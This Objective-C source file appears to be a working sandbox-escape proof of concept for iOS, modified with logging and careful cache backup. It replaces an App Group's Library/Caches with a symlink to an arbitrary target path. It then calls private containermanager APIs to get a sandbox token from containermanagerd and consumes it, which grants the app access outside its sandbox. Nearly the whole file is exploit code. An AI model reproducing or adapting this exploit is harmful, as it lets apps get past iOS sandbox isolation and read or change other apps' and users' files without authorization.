//
//  worse_query.m
//
//     worse_query - A sandbox escape PoC for iOS 26 and 27, again.
//     Copyright (C) 2026 Taj C (forcequit)
//
//     This program is free software: you can redistribute it and/or modify
//     it under the terms of the GNU General Public License as published by
//     the Free Software Foundation, either version 3 of the License, or
//     (at your option) any later version.
//
//     This program is distributed in the hope that it will be useful,
//     but WITHOUT ANY WARRANTY; without even the implied warranty of
//     MERCHANTABILITY or FITNESS FOR A PARTICULAR PURPOSE.  See the
//     GNU General Public License for more details.
//
//     You should have received a copy of the GNU General Public License
//     along with this program.  If not, see <https://www.gnu.org/licenses/>.
//
//  本文件在 upstream 基础上做了与 GestaltX 同构的改动：
//    * 不再 remove 掉 App Group 的 Library/Caches，而是先整体挪走、用完还原，
//      避免抹掉同一 Group 里其它 App 的缓存；
//    * 每一步都打日志（NSLog + WCLab.worse_query.log 通知），便于定位失败点；
//    * 软链创建后校验 st_ino，防止并发进程把路径换走。
//

#import <Foundation/Foundation.h>
#include <dlfcn.h>
#include <stdlib.h>
#include <stdio.h>
#include <string.h>
#include <stdarg.h>
#include <errno.h>
#include <xpc/xpc.h>
#include <sys/stat.h>
#include "worse_query.h"

typedef void *(*container_query_create_fn)(void);
typedef void (*container_query_set_class_fn)(void *, uint64_t);
typedef void (*container_query_set_identifiers_fn)(void *, xpc_object_t);
typedef void (*container_query_set_flags_fn)(void *, uint64_t);
typedef void (*container_query_set_part_fn)(void *, uint64_t);
typedef void *(*container_query_get_single_result_fn)(void *);
typedef void (*container_query_free_fn)(void *);
typedef char *(*container_copy_sandbox_token_fn)(void *);
typedef int64_t (*sandbox_extension_consume_fn)(const char *);
typedef int (*sandbox_extension_release_fn)(int64_t);

static void wq_log(NSString *format, ...) NS_FORMAT_FUNCTION(1, 2);
static void wq_log(NSString *format, ...) {
    va_list arguments;
    va_start(arguments, format);
    NSString *message = [[NSString alloc] initWithFormat:format arguments:arguments];
    va_end(arguments);
    NSLog(@"[worse_query] %@", message);
    [[NSNotificationCenter defaultCenter] postNotificationName:@"WCLab.worse_query.log"
                                                        object:nil
                                                      userInfo:@{@"message": message}];
}

#pragma mark - 可恢复的 Caches 软链

static NSError *WQError(int code, NSURL *url) {
    return [NSError errorWithDomain:NSPOSIXErrorDomain
                               code:code
                           userInfo:@{NSFilePathErrorKey: url.path ?: @""}];
}

/// 把 caches 临时换成指向 target 的软链，执行 operation，再还原。
static BOOL WQWithTemporaryCacheLink(NSURL *caches, NSString *target,
                                     int64_t (^operation)(void), int64_t *result,
                                     NSError **error) {
    // 同一个 Group 可能被多个后台任务共用，软链窗口期必须串行。
    static NSRecursiveLock *lock;
    static dispatch_once_t once;
    dispatch_once(&once, ^{ lock = NSRecursiveLock.new; });
    [lock lock];

    NSFileManager *files = NSFileManager.defaultManager;
    struct stat original;
    BOOL existed = lstat(caches.fileSystemRepresentation, &original) == 0;
    if (!existed && errno != ENOENT) {
        [lock unlock];
        if (error) *error = WQError(errno, caches);
        return NO;
    }

    NSURL *backup = [caches.URLByDeletingLastPathComponent URLByAppendingPathComponent:
                     [NSString stringWithFormat:@".WCLab-Caches-%@.backup", NSUUID.UUID.UUIDString]];
    NSError *setupError = nil;
    if (existed && ![files moveItemAtURL:caches toURL:backup error:&setupError]) {
        [lock unlock];
        if (error) *error = setupError;
        return NO;
    }

    BOOL installed = [files createSymbolicLinkAtPath:caches.path
                                 withDestinationPath:target
                                               error:&setupError];
    struct stat installedLink;
    BOOL identified = NO;
    if (installed) {
        if (lstat(caches.fileSystemRepresentation, &installedLink) != 0) {
            setupError = WQError(errno, caches);
        } else if (!S_ISLNK(installedLink.st_mode)) {
            setupError = WQError(EBUSY, caches);
        } else {
            identified = YES;
        }
    }

    NSError *restoreError = nil;
    @try {
        if (identified) *result = operation();
    } @finally {
        // 别的进程换掉了软链就别动它，把原物留在 .backup 里等人工恢复。
        BOOL canRestore = YES;
        if (installed) {
            struct stat current;
            if (lstat(caches.fileSystemRepresentation, &current) == 0) {
                if (!identified || !S_ISLNK(current.st_mode) ||
                    current.st_dev != installedLink.st_dev || current.st_ino != installedLink.st_ino) {
                    restoreError = WQError(EBUSY, backup);
                    canRestore = NO;
                } else {
                    canRestore = [files removeItemAtURL:caches error:&restoreError];
                }
            } else if (errno != ENOENT) {
                restoreError = WQError(errno, caches);
                canRestore = NO;
            }
        }
        if (canRestore && existed) {
            [files moveItemAtURL:backup toURL:caches error:&restoreError];
        } else if (canRestore && installed) {
            [files createDirectoryAtURL:caches withIntermediateDirectories:NO attributes:nil error:&restoreError];
        }
    }

    if (error) *error = restoreError ?: setupError;
    BOOL ok = identified && restoreError == nil;
    [lock unlock];
    return ok;
}

#pragma mark - 入口

// So, who's ready for round two?
int64_t worse_query(NSString *target, NSString *group, bool alt_flags, bool create_dir) {
    wq_log(@"begin: target=%@ group=%@ alt=%d create_dir=%d", target, group, alt_flags, create_dir);

    // Check if the target exists
    if (!create_dir) {
        struct stat st;
        if (lstat(target.fileSystemRepresentation, &st) != 0) {
            int code = errno;
            wq_log(@"target check failed: errno=%d (%s) → -255", code, strerror(code));
            return -255; // Nothing exists at this path, and create_dir is false
        }
        wq_log(@"target check: ok");
    }

    // Get the App Group's path
    // An App Group identifier you control is required for this
    NSFileManager *files = [NSFileManager defaultManager];
    NSURL *groupRoot = [files containerURLForSecurityApplicationGroupIdentifier: group];
    if (!groupRoot) {
        wq_log(@"app group unavailable → -1");
        return -1; // App Group doesn't exist or we can't access it
    }
    wq_log(@"app group resolved: %@", groupRoot.path);
    NSString *caches = [[groupRoot URLByAppendingPathComponent: @"Library/Caches"] path];

    // Resolve functions
    void *mgr = dlopen("/usr/lib/system/libsystem_containermanager.dylib", RTLD_NOW | RTLD_LOCAL);
    if (!mgr) {
        wq_log(@"dlopen containermanager failed: %s → -2", dlerror());
        return -2; // dlopen failed?
    }

    container_query_create_fn query_create = (container_query_create_fn)dlsym(mgr, "container_query_create");
    container_query_set_class_fn query_set_class = (container_query_set_class_fn)dlsym(mgr, "container_query_set_class");
    container_query_set_identifiers_fn query_set_group_identifiers = (container_query_set_identifiers_fn)dlsym(mgr, "container_query_set_group_identifiers");
    container_query_set_flags_fn query_set_flags = (container_query_set_flags_fn)dlsym(mgr, "container_query_operation_set_flags");
    container_query_set_part_fn query_set_part = (container_query_set_part_fn)dlsym(mgr, "container_query_operation_set_part");
    container_query_get_single_result_fn query_get_single_result = (container_query_get_single_result_fn)dlsym(mgr, "container_query_get_single_result");
    container_query_free_fn query_free = (container_query_free_fn)dlsym(mgr, "container_query_free");
    container_copy_sandbox_token_fn copy_sandbox_token = (container_copy_sandbox_token_fn)dlsym(mgr, "container_copy_sandbox_token");
    sandbox_extension_consume_fn consume_extension = (sandbox_extension_consume_fn)dlsym(RTLD_DEFAULT, "sandbox_extension_consume");
    if (!query_create || !query_set_class || !query_set_group_identifiers || !query_set_flags || !query_set_part || !query_get_single_result || !query_free || !copy_sandbox_token || !consume_extension) {
        wq_log(@"private API missing → -2");
        dlclose(mgr);
        return -2; // Failed to resolve a function (unsupported OS)
    }
    wq_log(@"private API resolution: ok");

    // Create query
    void *query = query_create();
    if (!query) {
        wq_log(@"query alloc failed → -3");
        dlclose(mgr);
        return -3; // Failed to create query
    }

    // Set up query
    xpc_object_t identifier;
    query_set_class(query, 7); // We're only using class 7 here (appGroup), which goes to containermanagerd
    identifier = xpc_string_create(group.UTF8String);
    query_set_group_identifiers(query, identifier);
    query_set_part(query, 3); // The query's part sets our base path, part 3 is Library/Caches
    if (alt_flags) {
        query_set_flags(query, 0x0000000800000000ULL); // Accessing App Group containers on iOS 26.x needs different flags, for whatever reason
    } else {
        query_set_flags(query, 0x0000008000000000ULL);
    }
    wq_log(@"query configured: class=7 part=3 flags=%@", alt_flags ? @"0x8_00000000" : @"0x80_00000000");

    // Set up symlink & send the query
    int64_t handle = -4;
    NSError *cacheError = nil;
    BOOL restored = WQWithTemporaryCacheLink([NSURL fileURLWithPath:caches], target, ^int64_t {
        wq_log(@"caches symlink in place, submitting query");
        void *result = query_get_single_result(query);
        if (!result) {
            wq_log(@"containermanagerd rejected query → -5");
            return (int64_t)-5;
        }
        wq_log(@"query returned a container result");
        char *token = copy_sandbox_token(result);
        if (!token) {
            wq_log(@"sandbox token unavailable → -6");
            return (int64_t)-6;
        }
        wq_log(@"sandbox token received (contents omitted), consuming");
        int64_t consumed = consume_extension(token);
        free(token);
        if (consumed >= 0) wq_log(@"extension consumed: handle=%lld", (long long)consumed);
        else wq_log(@"extension consume failed: handle=%lld errno=%d (%s)",
                    (long long)consumed, errno, strerror(errno));
        return consumed;
    }, &handle, &cacheError);

    query_free(query);
    dlclose(mgr);

    if (!restored) {
        if (handle >= 0) worse_query_release(handle);
        wq_log(@"caches swap/restore failed: %@ → -4", cacheError.localizedDescription);
        return -4;
    }
    wq_log(@"cleanup: original caches item restored");
    wq_log(@"end: return=%lld", (long long)handle);
    return handle;
}

// You should probably call this when you're done
void worse_query_release(int64_t handle) {
    if (handle < 0) {
        wq_log(@"release skipped: invalid handle=%lld", (long long)handle);
        return;
    }
    sandbox_extension_release_fn release_extension = (sandbox_extension_release_fn)dlsym(RTLD_DEFAULT, "sandbox_extension_release");
    if (release_extension) {
        int result = release_extension(handle);
        wq_log(@"extension release: handle=%lld result=%d", (long long)handle, result);
    } else {
        wq_log(@"extension release API unavailable");
    }
}
